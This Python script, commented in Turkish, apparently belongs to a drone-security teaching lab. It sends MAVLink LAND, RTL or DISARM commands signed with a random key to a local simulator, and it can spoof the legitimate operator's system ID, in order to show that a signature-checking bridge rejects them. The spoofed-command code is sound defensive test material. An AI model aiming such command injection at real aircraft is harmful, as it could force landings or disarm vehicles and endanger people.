#!/usr/bin/env python3
"""Saldiri #5 - Sahte imza. Komutu RASTGELE bir anahtarla imzalar.

Amac: "imzali" bayragini koymanin tek basina yetmedigini gostermek. Kopru,
imzayi kendi gizli anahtariyla yeniden hesaplayip karsilastirdigi icin bu
komut REDDEDILIR. Yalnizca 127.0.0.1 uzerindeki yerel simulatore yoneliktir;
savunmanin dogru calistigini kanitlayan egitim amacli bir testtir.

--kimlik-taklidi ile mesru operatorun kimligini (sysid=254) da kullanir;
boylece sadece kimlik numarasina guvenmenin neden yetmedigi gorulur.
"""
import argparse
import os
import socket
import time

from pymavlink.dialects.v20 import common as mavlink2

ATTACKER_SYSID = 255
LEGIT_GCS_SYSID = 254
ATTACKER_COMPID = 190

CMDS = {
    "LAND": mavlink2.MAV_CMD_NAV_LAND,
    "RTL": mavlink2.MAV_CMD_NAV_RETURN_TO_LAUNCH,
    "DISARM": mavlink2.MAV_CMD_COMPONENT_ARM_DISARM,
}


class SignedSender:
    def __init__(self, host, port, sysid, compid, key):
        self.sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        self.sock.bind(("0.0.0.0", 0))
        self.addr = (host, int(port))
        self.mav = mavlink2.MAVLink(self, srcSystem=sysid, srcComponent=compid)
        self.mav.signing.secret_key = key
        self.mav.signing.sign_outgoing = True
        self.mav.signing.link_id = 0
        self.mav.signing.timestamp = int(time.time() * 1e5) & 0xFFFFFFFFFFFF

    def write(self, data):
        self.sock.sendto(data, self.addr)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", default="127.0.0.1:14561")
    ap.add_argument("--cmd", default="LAND", choices=list(CMDS.keys()))
    ap.add_argument("--repeat", type=int, default=3)
    ap.add_argument("--kimlik-taklidi", action="store_true",
                    help="mesru operatorun sysid'ini (254) kullan")
    args = ap.parse_args()

    sysid = LEGIT_GCS_SYSID if args.kimlik_taklidi else ATTACKER_SYSID
    host, port = args.target.split(":")
    # Saldirgan gercek anahtari bilmez; rastgele bir anahtar uretir.
    s = SignedSender(host, port, sysid, ATTACKER_COMPID, os.urandom(32))
    print(f"[saldiri] RASTGELE anahtarla imzali {args.cmd} -> {args.target} "
          f"(sysid={sysid})")
    for i in range(args.repeat):
        s.mav.command_long_send(
            1, mavlink2.MAV_COMP_ID_AUTOPILOT1,
            CMDS[args.cmd], 0, 0, 0, 0, 0, 0, 0, 0,
        )
        print(f"[saldiri] gonderildi ({i + 1}/{args.repeat})")
        time.sleep(0.5)
    print("[saldiri] tamam. (Savunma acikken reddedilmeli.)")


if __name__ == "__main__":
    main()
